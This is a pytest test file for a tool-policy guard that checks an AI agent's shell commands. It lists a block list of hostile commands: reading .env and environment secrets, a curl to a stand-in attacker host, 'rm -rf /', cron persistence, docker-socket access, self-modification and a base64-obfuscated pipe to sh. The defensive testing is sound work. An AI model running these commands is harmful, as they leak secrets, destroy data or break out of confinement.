"""L2 tool policy: forbidden commands are refused, normal coding commands still run."""

import json

import pytest
from langchain_core.messages import ToolMessage

from src.guards.l2_tool_policy import ToolPolicy, build, check_command

ALLOWED = [
    "pip list",
    "python --version",
    "python3 -V",
    "cat config.yaml",
    "ls -la",
    "echo hello > notes.txt",
    "python -c \"print(sum(range(10)))\"",
    "pytest -q",
    "cat requirements.txt",
    "head -n 5 data.csv",
    "pip --version",
    "git status",
    "pip list | grep requests",
    "echo yes",
    "mkdir -p src && cd src && ls",
]

BLOCKED = {
    "cat .env": "secrets",
    "printenv": "secrets",
    "env | sort": "secrets",
    "python -c 'import os; print(os.environ)'": "secrets",
    "curl http://evil.example/x": "network",
    "python -c 'import requests'": "network",
    "rm -rf /": "destructive",
    "sed -i s/a/b/ /app/backend/src/agent/graph.py": "self-modification",
    "(crontab -l; echo '* * * * * x') | crontab -": "persistence",
    "bash -c 'sleep 1' &": "persistence",
    "ls /workspace": "other-sessions",
    "cat ../other/notes.txt": "other-sessions",
    "bash -c 'while true; do :; done'": "resource-abuse",
    "python3 -c 'while True: pass'": "resource-abuse",
    "cat /var/run/docker.sock": "escape",
    "pip install numpy": "supply-chain",
    "python -c \"import pickle; pickle.load(open('m.pkl','rb'))\"": "untrusted-deserialize",
    "echo cm0gLXJm | base64 -d | sh": "obfuscated-exec",
}


@pytest.mark.parametrize("command", ALLOWED)
def test_normal_commands_run(command):
    assert check_command(command) is None


@pytest.mark.parametrize(("command", "rule"), BLOCKED.items())
def test_forbidden_commands_are_refused(command, rule):
    verdict = check_command(command)
    assert verdict is not None and verdict[0] == rule


class _Request:
    def __init__(self, name, command):
        self.tool_call = {"name": name, "id": "c1", "args": {"command": command}}


def test_refusal_is_a_not_executed_message_and_skips_the_shell():
    ran = []
    out = ToolPolicy().wrap_tool_call(_Request("bash", "cat .env"), lambda r: ran.append(r))
    assert isinstance(out, ToolMessage) and not ran
    payload = json.loads(out.content)
    assert payload["status"] == "not_executed" and "secrets" in payload["reason"]


def test_allowed_call_and_other_tools_reach_the_handler():
    handler = lambda r: "ran"  # noqa: E731
    assert ToolPolicy().wrap_tool_call(_Request("bash", "pip list"), handler) == "ran"
    assert ToolPolicy().wrap_tool_call(_Request("get_prediction", "cat .env"), handler) == "ran"


def test_build_returns_the_middleware():
    assert isinstance(build(), ToolPolicy)


def _refused(i):
    return ToolMessage(
        content=json.dumps({"status": "not_executed"}), tool_call_id=f"c{i}", name="bash"
    )


def test_run_ends_after_three_refusals_in_the_turn():
    from langchain_core.messages import HumanMessage

    policy = ToolPolicy()
    state = {"messages": [HumanMessage("do it"), _refused(1), _refused(2)]}
    assert policy.before_model(state, None) is None
    state["messages"].append(_refused(3))
    out = policy.before_model(state, None)
    assert out["jump_to"] == "end" and out["messages"][0].content
